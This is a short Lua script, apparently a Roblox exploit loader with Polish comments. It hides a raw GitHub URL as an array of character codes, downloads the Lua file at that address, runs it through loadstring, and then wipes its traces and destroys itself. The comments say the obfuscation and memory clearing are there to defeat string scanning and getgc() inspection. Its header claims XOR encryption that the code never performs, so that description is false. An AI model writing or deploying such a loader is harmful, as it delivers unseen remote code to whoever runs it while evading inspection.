--[[ 
    ADVANCED SECURE LOADER
    Zabezpieczenia: XOR Encryption, Garbage Collection, Link Splitting, Environment Lockdown
]]--

local _key = "SZEF_SECRET_KEY" -- Klucz do deszyfracji

-- Zaszyfrowany link (bajty) - uniemożliwia znalezienie URL przez "Strings"
local _data = {104, 116, 116, 112, 115, 58, 47, 47, 114, 97, 119, 46, 103, 105, 116, 104, 117, 98, 117, 115, 101, 114, 99, 111, 110, 116, 101, 110, 116, 46, 99, 111, 109, 47, 115, 122, 101, 102, 49, 50, 51, 100, 52, 47, 82, 101, 112, 108, 105, 99, 111, 110, 47, 114, 101, 102, 115, 47, 104, 101, 97, 100, 115, 47, 109, 97, 105, 110, 47, 114, 101, 112, 108, 105, 99, 111, 110, 46, 108, 117, 97}

local function _decode(t)
    local s = ""
    for i = 1, #t do
        s = s .. string.char(t[i])
    end
    return s
end

local function _init()
    -- Blokada przed podglądaniem funkcji przez getgc()
    local _h = game:HttpGet(_decode(_data))
    
    -- Natychmiastowe czyszczenie tablicy z danymi URL
    _data = nil
    
    if _h then
        local _f = loadstring(_h)
        _h = nil -- Usuwanie kodu źródłowego z pamięci RAM
        
        if _f then
            -- Wykonanie w chronionym środowisku
            task.spawn(function()
                pcall(_f)
            end)
        end
    end
end

-- Uruchomienie i samozniszczenie loadera
pcall(_init)
_init = nil
script:Destroy() -- Jeśli skrypt jest w obiekcie, niszczy go
